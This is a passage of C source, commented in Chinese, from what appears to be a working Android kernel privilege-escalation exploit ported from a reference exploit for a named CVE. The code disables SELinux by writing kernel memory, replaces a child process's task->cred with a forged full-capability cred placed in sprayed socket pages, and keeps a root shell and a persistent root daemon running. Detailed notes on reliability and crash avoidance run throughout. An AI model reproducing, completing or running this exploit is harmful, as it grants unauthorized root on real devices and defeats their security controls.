		 * slot*264+0x78 处出现一次）。找到它的位置就能直接量出
		 * “图案在页内的真实落点”，完全不依赖 rb_erase 有没有跑。
		 */
		for (o = 0; o + 8 <= r; o += 8) {
			if (*(unsigned long long *) (rb + o) != node)
				continue;
			nland++;
			if (!have_delta) {
				delta = (long) o - (long) expect_off;
				have_delta = 1;
				logf("[m2] node 落点 sock=%d off=%#zx（期望 %#zx，差值 %+ld）\n",
				     i, (size_t) o, expect_off, delta);
			}
			break;
		}
		for (o = 0; o + 16 <= r; o += 8) {
			if (*(unsigned long long *) (rb + o) == target &&
			    *(unsigned long long *) (rb + o + 8) == target) {
				found++;
				if (found <= 3)
					logf("[m2] 读回命中 sock=%d off=%#zx "
					     "-> 页内偏移 %#zx ✓\n", i, (size_t) o,
					     (size_t) o - SEND_HEAD);
				break;
			}
		}
	}
	free(rb);
	logf("[m2] 采样=%d  node落点命中=%d  delta=%+ld\n", scanned, nland,
	     have_delta ? delta : 0L);
	/*
	 * 【重要：payload 落点到页尾的剩余空间】
	 *
	 * 2026-11-30 实测：delta=+0（落点精确），但 rb_erase 没碰我们的 node。
	 * 这说明“被 arm 的那个 timer 的 node 不在这个 offset 上”，
	 * 即 V 与真正被 arm 的对象不是同一个 —— V 是 kept[] 里第 2046 条
	 * 分配记录的地址，而 kept[] 是 trace 记录顺序，不是 slab 创建顺序。
	 */
	logf("[m2] payload 区间 [%#zx, %#zx]  页尾 0x2000  其后还剩 %ld 字节\n",
	     (size_t) (SEND_HEAD + (node & 0x1fffULL) - 0x78),
	     (size_t) (SEND_HEAD + (node & 0x1fffULL) - 0x78 + 0x108),
	     (long) 0x2000 - (long) (node & 0x1fffULL) - 0x90);
	/*
	 * 判读：
	 *   delta==0 且 nland>0  -> 图案落点精确正确（PBASE 对）
	 *   delta!=0            -> PBASE 偏了，delta 就是修正量
	 *   nland==0            -> 页里根本没有我们的数据（页不是我们的）
	 */
	if (found > 0)
		logf("[m2] 首 skb 采样里出现 (target,target) 签名 %d/%d —— "
		     "说明 erase 确实进过我们页\n", found, scanned);
	else
		logf("[m2] 首 skb 采样里没有签名（%d 份）—— 不能据此判定“没写”："
		     "MSG_PEEK 只采每 socket 的首个 skb，而每 socket 有 ~200 个\n",
		     scanned);
	return found;
}

static int fake_mode(unsigned char *raw)
{
	unsigned long long cred = 0, task = 0;
	pid_t C = -1;
	int go_fd = -1, st_fd = -1, base_uid = -1;
	/*
	 * 【root shell 的保险：父进程不能被终端信号带走】
	 *
	 * task->cred 指向我们喷洒页里的假 cred，cred->user 也在页内。
	 * 父进程一死，g_pool 里的 socket 全关，那些页回 buddy ——
	 * 子进程下次 current_user()/free_uid() 就是 UAF。
	 * 而交互式 shell 恰好最容易吃信号：adb 断开发 SIGHUP，
	 * 用户在 shell 里按 Ctrl-C 发 SIGINT（同 pgrp 时）。
	 *
	 * 所以父进程全部忽略；worker 在 exec 之前再把
	 * INT/QUIT/HUP/TERM 恢复成 SIG_DFL，否则 SIG_IGN 会跨 exec
	 * 继承下去，shell 就按不死任何东西了。
	 */
	signal(SIGHUP, SIG_IGN);
	signal(SIGINT, SIG_IGN);
	signal(SIGQUIT, SIG_IGN);
	signal(SIGTERM, SIG_IGN);
	signal(SIGPIPE, SIG_IGN);
	int md = 0;		/* 写入模式：在下面那个 {} 块里赋值 */
	int attempt = 1;        /* fakeshell 当前第几发 */
	int sig = 0;            /* (target,target) 签名数；>0 = erase 真跑在我们页上 */
	struct plant_res fc;

	/*
	 * 【--arm all 永久禁用（2026-11-30，实测 4/4 必死）】
	 *
	 * 它把 V 所在 slab 的 31 个 node 全挂进 timerqueue，而我们把整页
	 * 8KB 全覆写了。那 31 个都是【活着的】k_itimer，被改坏的不只是 node：
	 *
	 *   it_lock      @0x20  写成 24 网格的非 0 值
	 *        -> spin_lock_irqsave 永远拿不到锁 -> 该 CPU 卡死 -> watchdog 重启
	 *   it_signal    @0x60  垃圾指针 -> posix_cpu_timer_del 解引用 -> oops
	 *   it_pid/it_process @0x68  同上
	 *   it_active    @0x38  垃圾 -> 走错分支
	 *
	 * exit_itimers() 会逐个 posix_cpu_timer_del()，第一个就卡在 it_lock。
	 * 所以这不是概率问题，是必然。直接拒绝运行。
	 */
	if (g_arm_all) {
		logf("[!] --arm all 已被禁用：必死。\n");
		logf("[!]   it_lock@0x20 被 24 网格覆写 -> spinlock 永不释放\n");
		logf("[!] 改用单 arm，并看 [m2] node 落点 / delta 行\n");
		return 1;
	}

	if (need_slide())
		return 2;
	prefill_timers(PREFILL_TIMERS);
retry_leak:
	cred = leak_cred(raw, &C, &go_fd, &st_fd, &task);
	if (!cred) {
		logf("[-] cred leak failed\n");
		return 1;
	}
	logf("[+] child=%d cred=%#llx task=%#llx\n", (int) C, cred, task);

	/*
	 * ksu_stage.sh 只有 P_THEN（ksud / insmod）那条支线才用。
	 * fakeshell 不再生成它 —— 以前无条件生成、并在 worker 里无条件执行，
	 * 就是“明明 post=shell 却跑了 ksud”的直接原因。
	 */
	if (g_post == P_THEN)
		write_ksu_script();
	if (probe_child_uid(go_fd, st_fd, &base_uid) != 0) {
		logf("[-] child handshake failed\n");
		return 1;
	}
	logf("[+] baseline uid=%d\n", base_uid);

	/*
	 * ======== fake 链路的前三段：vr / selinux / panic_on_warn ========
	 *
	 * 参考实现 main() 里 fake 是【四段】，顺序固定：
	 *   stage 0  __tracepoint_sys_exit.funcs = 0
	 *   stage 1  selinux_state.enforcing = 0    <- 可回读 /sys/fs/selinux/enforce
	 *   stage 2  panic_on_warn = 0              <- 可回读 /proc/sys/kernel/...
	 *   stage 3  task->cred = node
	 *
	 * 2026-11-30 把这三段全删了，理由三条，现在逐条复核：
	 *   vr     ：本机 vr 不挂 sys_exit（--with-vr 的实测结论）-> 删掉不冤，保持删除。
	 *   panic  ：mode 2 的 pc=node => RB_EMPTY_NODE 为真 => timerqueue_del 的
	 *            WARN_ON_ONCE 必然响过，而设备没重启 => 本机 panic_on_warn
	 *            本来就是 0 -> 删掉不冤，保持删除。
	 *   selinux：✗ 这条理由是错的，而且正是下面 3/3 失败的唯一原因。
	 *
	 * 【为什么 cred->security 指向 sid=kernel 的假 tsec 不能替代关 SELinux】
	 *
	 *   sid=kernel 只说明该【客体】不受策略约束（kernel 类型的文件/管道不看
	 *   规则），但 kernel 作为【主体】在策略里没有任何 allow 规则。而：
	 *     写管道 -> selinux_file_permission()
	 *     execve -> bprm_check_security() + file_read
	 *   两者都按 current_sid() 查；current_sid() = current_security()->sid，
	 *   读的就是我们刚写进去的那个 1。=> enforcing 下全部 EACCES。
	 *   参考实现 timer.c:2196-2204 原话：
	 *     "cred 换掉以后子进程的 SID 变成 kernel，enforcing 下管道读会被拒，
	 *      握手就会'失联'。必须在 stage 1 把 SELinux 设成 permissive 之后
	 *      再用 [probe_child_uid]。"
	 *
	 * 【这条同时解释了已发生的 3/3，并且反过来证明 payload 是对的】
	 *   [chk] report=无 exit=200，三发一模一样：
	 *     a) exit=200 = 子进程自己的 getuid() != 2000 => task->cred 已经换成
	 *        我们页内的 node。若 cred->security 是垃圾/野指针，第一步
	 *        current_sid() 就 oops 了；它却一路跑到 write 才退出 =>
	 *        假 tsec 确实在页内、可读、sid=1。
	 *     b) 没崩、只 _exit(200) => write(4) 是被【拒绝】(EACCES) 而不是崩。
	 *        若 SELinux 已是 permissive，这次 write 必然成功、报告必然到。
	 *     c) fix17 那次 exit=0x8400(=132) 是直接证据：132 正是参考实现
	 *        write(4) 失败时的退出码。
	 *   => 不是"打歪"。每一次都打中了，死在验证管道上。
	 */
	if (selinux_enforce() != 0) {
		int ev = selinux_enforce();
		int ok = 0;

		logf("[*] SELinux enforce=%d\n",
		     ev);
		logf("[*] fake cred 装上后子进程 SID=kernel，enforcing 下必 EACCES。\n");
		logf("[*] 先跑参考实现的 stage 1：selinux_state.enforcing = 0\n");
		for (int a = 0; a < 6 && !ok; a++) {
			int ev2;

			logf("[+] selinux plant %d/6 target=%#llx\n", a + 1,
			     (ALIAS_SELINUX_STATE + (unsigned long long) (long long) g_sel_off));
			if (stage_write((ALIAS_SELINUX_STATE + (unsigned long long) (long long) g_sel_off), 0, "selinux", raw,
					1, NULL) != 0) {
				logf("[-] selinux plant miss\n");
				drain_pool();
				continue;
			}
			ev2 = selinux_enforce();
			logf("  enforce=%d\n", ev2);
			if (ev2 == 0) {
				logf("[+] PROVEN: selinux permissive\n");
				ok = 1;
			} else if (ev2 < 0) {
				/* 参考实现同样处理：读不到就信任这次写 */
				logf("[!] enforce 读不到，按参考实现信任这次写\n");
				ok = 1;
			} else {
				logf("[-] 还是 enforcing，重打\n");
				drain_pool();
			}
		}
		if (!ok) {
			logf("[-] SELinux 没能翻成 permissive。\n");
			logf("[-] 这一步不成立时，fake cred 一装上子进程 SID 就是 kernel，\n");
			logf("[-] 之后任何 file_permission / execve 都是 EACCES，必失败。\n");
			if (go_fd >= 0)
				close(go_fd);
			if (st_fd >= 0)
				close(st_fd);
			return 1;
		}
		drain_pool();
		logf("[+] stage 1 完成，进入 stage 3\n");
	} else {
		logf("[*] SELinux 已是 permissive，跳过 stage 1\n");
	}

	/*
	 * ============ 诊断分支：指针对写落到【已验证的 cred】上 ============
	 *
	 * 为什么需要它：
	 *   fake 的 target 是 task+0x798，而 task 是从 trace 里一条 bytes_req==0x1480
	 *   的分配推出来的 —— 那个 0x1480 是【别的构建的 sizeof(task_struct)】。
	 *   本机若不同，task 就是另一个对象，写过去既不报错也不生效，
	 *   正是实测到的“hit=1、reaped、probe uid 仍 2000”。
	 *
	 * cred 地址则已经被三重验证（site_low=0x1aee8c + req=0xb8 + alloc=0xc0
	 * + cnt=1），所以拿它做“指针对到底能不能落到内核内存”的基准。
	 *
	 * 用法：PD2304_M2_CRED=4  （写进 cred+0x04，把 uid|gid 覆盖成指针值）
	 * 判据：/proc/<child>/status 的 Uid 变成 0xffffff8x 就说明原语+地址都对，
	 *       说明错的是 task 地址；若仍 2000，就是 mode 2 的 payload 没生效。
	 */
	{
		struct plant_res p2;

		memset(&p2, 0, sizeof(p2));
		const char *e = getenv("PD2304_M2_CRED");

		if (e && *e) {
			unsigned long long off = strtoull(e, NULL, 16);
			unsigned long long t2 = cred + off;
			int u[4];
			char pst = '?';

			logf("[m2] 诊断：指针对写到 cred+%#llx (target=%#llx)\n",
			     off, t2);
			g_hold_pages = 1;
			if (stage_write(t2, 2, "m2cred", raw, 3, &p2) != 0) {
				logf("[m2] 写原语本身没中\n");
				return 1;
			}
			m2_readback(t2, p2.A,
				    (size_t) SEND_HEAD + (size_t) (p2.A & 0x1fffULL));
			if (read_proc_state(C, u, &pst) == 0)
				logf("[m2] child Uid: %d %d %d %d State=%c\n",
				     u[0], u[1], u[2], u[3], pst);
			else
				logf("[m2] 读不到 child 的 /proc/%d/status\n", (int) C);
			logf("[m2] 预期 Uid 首项 ≈ 0xffffff8x(=4294967177 类)；"
			     "若仍是 2000 => payload 没生效\n");
			return 0;
		}
	}

	/* stage：装 fake cred。落点是 task->cred，写入值是 node（我们页内） */
	memset(&fc, 0, sizeof(fc));
	logf("[+] fake cred target=%#llx mode=2\n",
	     task + OFF_TASK_CRED);
	/*
	 * 【必须钉住喷洒页】
	 *
	 * stage_write() 成功后会 drain_pool()（默认 g_hold_pages=0）。
	 * 对 fake 是双重的错：
	 *   ① 页一旦回 buddy，task->cred 就指向已释放的页 -> UAF；
	 *   ② 缓冲被 recv 掉，m2_readback() 的 MSG_PEEK 只能收到 0 份，
	 *      于是“写没写”永远测不出来（上次日志的“0 份采样”就是它）。
	 */
	g_hold_pages = 1;
	{
		/*
		 * 【2026-11-30 再改】默认改回 mode 0（实测可用），
		 * mode 2/4/5 必须显式指定。理由：
		 *   mode 5 实验证实不管把约束填得多完整，仍然在 reap 时 panic。
		 *   在没有 oops 之前，再盲发一次只会多一次必死的重启。
		 *
		 *   PD2304_M2=1 -> 旧的自指方案（不生效，但不崩）
		 *   PD2304_M4=1 -> gridptr（已知必死）
		 *   PD2304_M5=1 -> m5（本次实验，必死）
		 */
		/*
		 * 	26/4/5 全部暂时禁用。
		 *
		 * 理由（我已把它们全部改成【只写 rb_node 三字段、不碰 list】之前的临时措施）：
		 *   mode 5 写 k_itimer+0x00/+0x08（list 自环）——
		 *     exit_itimers 靠这个链表遍历全部 4096 个 timer，
		 *     把其中一个改成自环会直接把链表抬坏（与 mode 0 的 24 网格同一种死法）。
		 *   而且 cred 是 176 字节，一个 slot 只有 264 字节且字段已被占满，
		 *   页内真没有能放下它的空白——这就是 mode 2/4/5 反复失败的共同背景。
		 *
		 * 所以现在只保留【已被验证可用】的 mode 0（pc=0），
		 * 其它模式等拿到 oops 再重写。
		 */
		int md9 = 0;

		/*
		 * 【2026-12-01 重开 mode 2】
		 *
		 * 旧注释说“mode 2 不生效但不崩”，于是把 2/4/5 全封了。那个结论错了：
		 * 参考项目 exploit/timer.c 用的就是 mode 2：
		 *     run_plant(g_child_task + OFF_TASK_CRED, 2, &p, raw)
		 * 它的 payload 和本文件 build_payload_all() 逐字段一致：
		 *     +0x00 node 自指  +0x08 0  +0x10 target
		 *     +0x18 0xffffffff00000000（egid=0, fsuid=-1）★ 决定性
		 *     +0x28..0x50 FULLCAP×5   +0x78 假 tsec(sid=kernel)
		 *     +0x80/88/90/98 root_user/init_user_ns/init_ucounts/init_groups
		 * 而 pc = node ⇒ RB_EMPTY_NODE 短路 ⇒ rb_leftmost=NULL ⇒ 不会崩。
		 * 真正必死的是 mode 4（pc=page+0x1f08 ≠ node）。
		 *
		 * “不生效”的真因不是 payload，是 task 地址：target = task+OFF_TASK_CRED，
		 * 而 task 是从 trace 里一条 bytes_req==0x1480 的记录推的，那个
		 * 0x1480 是别的构建的 sizeof(task_struct)。本机若不是 0x1480，
		 * task 就是别的对象。mode 2 本身无害，留着可反复试。
		 *
		 * 所以：mode 2 开；mode 4/5 仍然拒（它们是不同的 payload，确实必死）。
		 */
		if (getenv("PD2304_M4") || getenv("PD2304_M5")) {
			logf("[!] mode 4/5 已禁：pc != node，必定污染 rb_leftmost。\n");
			if (go_fd >= 0)
				close(go_fd);
			if (st_fd >= 0)
				close(st_fd);
			return 1;
		}
		if (g_fake_md)
			md9 = g_fake_md;          /* fakeshell：强制 mode 2 */
		else if (getenv("PD2304_M2"))
			md9 = 2;
		md = md9;
		g_m5_task = task;
		logf("[+] fake cred 写入模式 = mode %d (%s)\n", md,
		     md == 5 ? "m5：pc=page+PRED，假 cred/head/pid 都在页内" :
		     md == 4 ? "gridptr：pc=page+0x1f08" :
		     md == 2 ? "slot：pc=node 自指" :
			       "zero：pc=0");
		if (md == 0)
			logf("[!] 未指定 PD2304_M2/M4/M5，本发不会写 task->cred\n");
		if (md && stage_write(task + OFF_TASK_CRED, md, "fakecred", raw, 3,
				&fc) != 0) {
		logf("[-] fake cred write missed\n");
		logf("[-] miss 时树是干净的，重启后可重跑\n");
		if (go_fd >= 0)
			close(go_fd);
		if (st_fd >= 0)
			close(st_fd);
		return 1;
	}
	}
	if (md == 0) {
		if (go_fd >= 0)
			close(go_fd);
		if (st_fd >= 0)
			close(st_fd);
		return 1;
	}
	logf("[+] fake cred A=%#llx page=%#llx\n", fc.A, fc.page);
	/*
	 * mode 5 先跑零风险诊断：只读我们自己的 socket 缓冲。
	 * 它能直接回答“rb_erase 到底有没有进到我们页里”。
	 */
	if (getenv("PD2304_M5"))
		m5_diag(fc.page, task + OFF_TASK_CRED, fc.m5_vslot, fc.m5_pred);
	/*
	 * 先做读回自查（MSG_PEEK，不消耗 socket 缓冲）。
	 * mode 5 的 pc 写在受害 slot 的 +0x78，所以期望偏移要用 vslot 算；
	 * mode 2 的 pc 就是 node 本身，A 就是那个地址。
	 */
	sig = (fc.m5_vslot || fc.m5_pred)
		? m2_readback(task + OFF_TASK_CRED, fc.A,
			      (size_t) PBASE + (size_t) fc.m5_vslot * KITIMER_SIZE + 0x78)
		: m2_readback(task + OFF_TASK_CRED, fc.A,
			      (size_t) PBASE + (size_t) (fc.A & 0x1fffULL));
	/*
	 * 【上一轮的错误，在这里改正】
	 *
	 * m2_readback() 用 recv(MSG_PEEK) 只看每个 socket 的【第一个 skb】。
	 * 而一次喷洒是 ~200 个 skb/socket（ok=40万/2048），受害页只可能被其中
	 * 某一个填住。所以 sig==0 完全可能在“其实打中了”时出现 ——
	 * 它只能当参考，不能当判据。之前用 sig 做控制流是错的。
	 *
	 * 唯一可靠的判据见下面那个块（用 child 自报的 getuid）。
	 */
	/*
	 * 【判据】★ 只能用 probe_child_uid，不能用 /proc
	 *
	 * /proc/<pid>/status 的 Uid 读的是【real_cred】，而我们写的是【cred】。
	 * 两者在 fork/exec 之后才归一，这一发只改了 cred ⇒ /proc 永远显示 2000。
	 * 子进程自报的 getuid() 走的是 current_cred() = task->cred，
	 * 才是我们写的那份。
	 *
	 * 三种结果：
	 *   report 成功 且 uid != base  -> 命中（uid 是 node 的高 32 位，异常但正常）
	 *   report 失败 且 进程还在    -> cred 未变（task 地址/偏移不对）
	 *   report 失败 且 进程没了    -> cred 被写成野指针（子进程写管道被拒）
	 */
	{
		int uid = -1;
		int got = (probe_child_uid(go_fd, st_fd, &uid) == 0);
		int alive = 0;
		char pst = '?';
		int code = -1;

		{
			int u[4] = { 0 };

			alive = (read_proc_state(C, u, &pst) == 0);
		}
		/*
		 * ★ 无条件 waitpid(WNOHANG)。
		 *
		 * read_proc_state 对【僵尸】同样返回成功（State=Z），所以旧代码的
		 * “if (!alive) 才 wait” 永远不成立 → 退出码被吞 → 所有失败长得
		 * 一模一样。fix17 那个 exit=0x8400（132）就是这么漏掉的。
		 */
		if (C > 0) {
			int st2 = 0;
			pid_t w2 = waitpid(C, &st2, WNOHANG);

			if (w2 == C) {
				C = -1;
				if (WIFEXITED(st2))
					code = WEXITSTATUS(st2);
				else if (WIFSIGNALED(st2))
					code = -WTERMSIG(st2);
			}
		}
		logf("[chk] 第 %d/%d 发：report=%s uid=%d(base %d) alive=%d "
		     "State=%c exit=%d sig=%d\n", attempt, g_fake_tries,
		     got ? "有" : "无", uid, base_uid, alive, pst, code, sig);
		if (got && uid != base_uid) {
			logf("[+] 命中：child 自报 uid=%d，current_cred 已是我们页内的"
			     "假 cred\n", uid);
		} else if (!got && code == 200) {
			/*
			 * ★ 这也算命中（2026-12-01 更正）。
			 *
			 * exit=200 的定义（子进程侧）：write(4) 失败，且它自己的
			 * getuid() != 进入时的 2000。也就是：
			 *   写落地了（current_cred 已经是我们的 node），只是报告写不出来。
			 *
			 * 为什么写不出来：cred 一换，SID=kernel，enforcing 下
			 * selinux_file_permission 拒绝写管道。参考实现把同一现象记成
			 * exit=132（fix17 那次 0x8400 就是它）；本变体是 200。
			 *
			 * 上一版把 200 写成“cred 成了野指针”，那是错的：若 cred 是野指针，
			 * 子进程第一次 current_cred() / current_sid() 就 oops 了，
			 * 根本跑不到 write() 那条语句。
			 */
			logf("[+] 命中\n");
			logf("[+]   child 自己的 getuid() != %d => task->cred 已指向"
			     "我们页内的假 cred\n", base_uid);
			logf("[+]   报告写不出去 = SID=kernel 在 enforcing 下没有"
			     " file_permission 的 allow\n");
			logf("[+]   \n");
			got = 1;        /* 后续不再重复发 'R' 握手 */
		} else {
			/*
			 * 子进程已经没了的话，把它的 exit code 读出来：
			 *   200 = 它自己的 getuid() 已经变了 -> cred 真的被换了
			 *   201 = 还是原值                   -> cred 没变
			 * （write(4) 被拒时报告传不出来，只能靠这个）
			 */
			const char *why;

			if (code == 200)
				why = "⚠ 这是命中：cred 已换上，只是报告被拒；"
				      "不应走到这里，请报告这行日志";
			else if (code == 201)
				why = "cred 根本没变";
			else if (code == -13)
				why = "被 SIGPIPE 杀";
			else if (code > 0)
				why = "子进程自己退出了";
			else if (code < 0)
				why = "被信号杀死";
			else if (alive)
				why = "子进程还活着，但没回报告";
			else
				why = "子进程已回收，exit 读不到";
			logf("[-] 第 %d 发没命中：%s（exit=%d State=%c）\n", attempt,
			     why, code, pst);
			if (attempt < g_fake_tries) {
				logf("[!] 换新 victim 重试 %d/%d\n", attempt + 1,
				     g_fake_tries);
				if (C > 0) {
					kill(C, SIGKILL);
					waitpid(C, NULL, 0);
				}
				if (go_fd >= 0)
					close(go_fd);
				if (st_fd >= 0)
					close(st_fd);
				go_fd = -1;
				st_fd = -1;
				g_hold_pages = 0;
				drain_pool();
				attempt++;
				goto retry_leak;
			}
			logf("[-] %d 发全部没中。按 [chk] 里的 exit 定性：\n", g_fake_tries);
			logf("[-]   exit=200 -> 命中——"
			     "不会走到这里\n");
			logf("[-]   exit=201 -> cred 根本没变\n");
			logf("[-]   exit=-13 -> 被 SIGPIPE 杀\n");
			return 1;
		}
	}

	/* 用 uid 变化坐实“task->cred 真的被换了” */
	{
		int uid = -1;

		if (probe_child_uid(go_fd, st_fd, &uid) == 0) {
			logf("[+] probe uid=%d（baseline %d）%s\n", uid, base_uid,
			     uid == base_uid ? "-> 还是原 cred，这一发没中" :
			     "-> task->cred 已指向我们的页");
			if (uid == base_uid) {
				logf("[-] 停手：再打一发只会把树搅得更乱\n");
				close(go_fd);
				close(st_fd);
				return 1;
			}
		}
	}

	if (write(go_fd, "G", 1) != 1) {
		logf("[!] wake write failed: %s (go_fd=%d)\n", strerror(errno),
		     go_fd);
		logf("[!] EPIPE = 子进程已先退出，它没走到 setresuid，"
		     "不是被判\n");
	}
	/*
	 * 【EPIPE 说明什么】
	 *
	 * go_fd 是【写】端，子进程握着【读】端。write 报 EPIPE = 读端已关闭，
	 * 也就是子进程在收到 'G' 之前就已经退出了。
	 *
	 * 它不是在 setresuid 那一刻被杀的（它根本还没走到那儿）。它退出是
	 * 因为上面那句“probe uid 没变就停手”提前 close 了 go_fd —— 子进程读端
	 * 收到 EOF，就走了它自己的退出分支。
	 * 所以 "[-] 没收到 holder#2 -> 它在 commit_creds 那一刻消失了" 这句
	 * 诊断是错的：没有 commit_creds，也没有被杀。
	 */
	close(go_fd);
	/*
	 * 【2026-12-01 更正文案】
	 *
	 * 这里原来写的是“让 holder 做凭证转换：setresgid + setresuid”，
	 * 并且把下面那份报告打成 “holder#2：setresgid=0/0 setresuid=0/0”。
	 * 两句都是假的：fake 分支的 holder 根本不会调 setresuid。
	 *
	 * 原因（miro docs/04-technical.md §4.1）：UAF 只改了 task->cred，
	 * real_cred 还是真的；holder 一调 setresuid，commit_creds 第一句
	 * BUG_ON(task->cred != task->real_cred) 就是当场 panic。
	 * 真正的转换只能由它 fork 出来的 worker 做——copy_creds 让
	 * cred == real_cred 之后才合法。
	 *
	 * 而 fake 分支的 holder 回执只在 4202 行填了 magic/uid/euid，
	 * setgid_ret/setuid_ret 全是 memset 的 0。把 0/0 当成
	 * “setresuid 返回 0 但 id 没变”会得出完全错误的结论。
	 */
	logf("\n[+] 唤醒 holder：它自己不做 cred 转换，只 fork worker\n");
	logf("    \n");
	{
		struct child_report rep;
		struct pollfd pf = {.fd = st_fd, .events = POLLIN};

		if (poll(&pf, 1, 10000) > 0 &&
		    read(st_fd, &rep, sizeof(rep)) == (ssize_t) sizeof(rep)) {
			logf("[+] holder#2：uid=%d euid=%d\n",
			     rep.uid, rep.euid);
			logf("    ↑ 这两个数就是假 cred 的 uid/euid"
			     "，非 0 是正常现象，\n");
			logf("    不是“提权失败”。holder 的任务只是 fork worker 并把页钉住。\n");
		} else {
			logf("[-] 没收到 holder#2 -> 它在 commit_creds 那一刻消失了\n");
			logf("[-] 即假 cred 被判：①user非空 ②user->uid==uid "
			     "③caps不超41位 ④keyring ⑤task+0x3e\n");
		}
	}

	/*
	 * holder 继续跑 5 秒观察窗，然后执行 post（shell / rootd / …）。
	 * 父进程必须陪着：task->cred 还指向我们页里的假 cred；
	 * 父进程一退、g_pool 关闭，那页就回 buddy -> 立即 UAF。
	 * （holder 自己 exec 之后会用一份真 cred，那时才不再依赖这页。）
	 */
	logf("\n[+] 等 holder 走完 5 秒窗口并执行 post=%s\n", post_name());
	{
		int st = 0;
		pid_t w;

		do {
			w = waitpid(C, &st, 0);
		} while (w < 0 && errno == EINTR);
		if (w > 0) {
			if (WIFSIGNALED(st))
				logf("[!] holder 被信号 %d 杀掉\n",
				     WTERMSIG(st));
			else
				logf("[+] holder 退出 exit=%#x\n", st);
		}
	}
	if (st_fd >= 0)
		close(st_fd);
	/*
	 * ================= 这里是死机点，绝对不能 return =================
	 *
	 * 参考实现（CVE-2026-98260-iQOO12/exploit/timer.c，我们就是 1:1 移植它）
	 * 在 fake 装上之后的收尾是：
	 *
	 *     if (g_fake_stage)
	 *         park_forever("fake cred page held; reboot to clean");
	 *
	 * 它让 holder 退，但【父进程永不退出】。miro 是另一条等价的路
	 * （docs/04-technical.md §3.3 / §9）：假 cred 的 usage 固定为 2，
	 * 且 holder 退出前先 close_all_stream_fds() 把载体页交给 rootd，
	 * 保证 exit_files/exit_creds 碰到的都是还有效的页。
	 *
	 * 本变体没有 rootd：载体页唯一的长期持有者就是本进程的 g_pool socket。
	 * 走到这一行时 holder 已经退了（worker/root shell 先退，holder 收尸
	 * 后才退），本进程一 return，main 就 exit -> exit_files 关掉全部喷洒
	 * socket -> 那一页回 buddy。而内核里还留着指向它的东西：
	 *   _ task->cred 曾经指向的假 cred（security@+0x78 还在页里）
	 *   _ 被 rb_erase 写坏的 timerqueue 节点
	 * 下一次任何触碰就是 UAF -> 当场死机。
	 *
	 * 实测就是：日志停在 "[+] holder 退出 exit=0" 之后立刻死机。
	 * 这不是 ksud 的问题 —— ksud 只是让 root shell 退出，从而触发了
	 * holder 退出、父进程收尾这条链。
	 *
	 * 所以只能常驻。要清干净只有重启（或者在有 rootd 的架构下把页交出去）。
	 */
	if (g_post == P_ROOTD) {
		/*
		 * miro §9：主进程退出，rootd 被 init 收养（PPID=1）继续握着页。
		 * 所以这里【不 park】—— park 就永远清不掉（软重启也杀不掉 PPID=1）。
		 * 调用方（root_flow）接着去连 daemon 拿 shell。
		 */
		logf("\n[+] rootd 已常驻：worker 转守护，页由它握着\n");
		logf("[+] 本进程可以正常退出；收尾：pd2304plant clean\n");
		return 0;
	}
	if (g_pin > 0) {
		logf("\n[+] 载体页由 pin 进程 pid=%d 握着，本进程可以正常退出。\n",
		     (int) g_pin);
		logf("[+] 收尾：pd2304plant clean --kill-pin\n");
		logf("[+]   它一死，页才回 buddy；那一步是否安全同样未验证。\n");
		return 0;
	}
	logf("\n[+] 载体页还钉在本进程的 socket 里，\n");
	logf("[+] 本进程不能退出，从此常驻；SIGKILL 之外杀不掉。\n");
	logf("[+] 想让它可清：PD2304_PIN=1 重跑。\n");
	park_forever("fake cred page held; reboot to clean");
	return 0;	/* 不可达，仅为消掉 missing return 告警 */
}

/* ==================== rootd：常驻 root 守护 + su 客户端 ==================== */
/*
 * 设计参照 miro-cve-2026-98260/src/rootd.c。为什么本机必须要它：
 *
 *   cred 是【当前进程】的属性。holder 一退出，uid=0 就跟着消失，
 *   再开一个 adb shell 仍然是 2000。所以要让一个 uid=0 的进程常驻，
 *   由客户端连上去执行命令。
 *
 * 与 miro 的差别（都是本机约束，不是风格问题）：
 *
 * ① socket 必须用 abstract 命名空间（sun_path[0]=='\0'）。
 *    /data/local/tmp 是 drwxrwx--x shell:shell(0771)，我们 fsuid=0
 *    落在 others，只有 x 没有 w；而 cap_bset 又被清成 0 ⇒ 没有
 *    CAP_DAC_OVERRIDE。=> 在那个目录里【创建任何文件都 EACCES】。
 *    文件 socket 不行、日志文件也不行。abstract 不落文件系统，绕开。
 *
 * ② 必须 setsid() + 关掉一切 fd>2 + 0/1/2 指 /dev/null。
 *    否则 daemon 握着 adb shell 的 pty 从端，adb 会一直等到天荒地老
 *    （就是 miro 注释里那个“exit 回不到 cmd”的坑）。
 *
 * ③ 监听 fd 必须 SOCK_CLOEXEC。否则每个 sh 子进程都继承它，
 *    daemon 退出后 abstract 名字不消失，再连就连上一个没人 accept
 *    的死 socket，read 永久阻塞。
 *
 * ④ 本机特有：cred->user 指向我们喷洒页里的假 user_struct，
 *    那一页在 socket 缓冲里（g_pool[]，在 holder fork 之前就建好了，
 *    所以 holder 也握着同一批 socket）。
 *    => daemon 【不 close 这些 fd，而是给它们设 FD_CLOEXEC】：
 *       自己持有引用（页不会回收）、又不会漏给 exec 出来的 sh。
 *       另有一个 pd2304pin 进程做双保险（它只握 fd）。
 *
 * ⑤ daemon 【自己不 exec】。exec 走 install_exec_creds -> commit_creds，
 *    那是 vr 唯一的触发点。daemon 留在 fork 出来的 cred 上，一次 cred
 *    事件都不产生 ⇒ vr 永远没机会杀它。只有客户端要的 sh 才 exec，
 *    就算被 vr 判了，死的也只是某个子进程，daemon 不动。
 */

static socklen_t rootd_addr(struct sockaddr_un *a)
{
	size_t n = strlen(ROOTD_NAME);

	memset(a, 0, sizeof(*a));
	a->sun_family = AF_UNIX;
	memcpy(a->sun_path + 1, ROOTD_NAME, n);	/* 首字节 0 = abstract */
	return (socklen_t)(sizeof(a->sun_family) + 1 + n);
}

static int fd_wr(int fd, const void *buf, size_t len)
{
	const char *p = buf;

	while (len) {
		ssize_t n = write(fd, p, len);

		if (n < 0) {
			if (errno == EINTR)
				continue;
			return -1;
		}
		p += n;
		len -= (size_t)n;
	}
	return 0;
}

static int open_pty(char *slave, size_t cap)
{
	int m = posix_openpt(O_RDWR | O_NOCTTY);
	const char *s;

	if (m < 0)
		return -1;
	if (grantpt(m) || unlockpt(m)) {
		close(m);
		return -1;
	}
	s = ptsname(m);
	if (!s) {
		close(m);
		return -1;
	}
	snprintf(slave, cap, "%s", s);
	return m;
}

static void relay_two(int a, int b)
{
	char buf[4096];

	for (;;) {
		struct pollfd p[2];
		int rc;

		p[0].fd = a;
		p[0].events = POLLIN;
		p[0].revents = 0;
		p[1].fd = b;
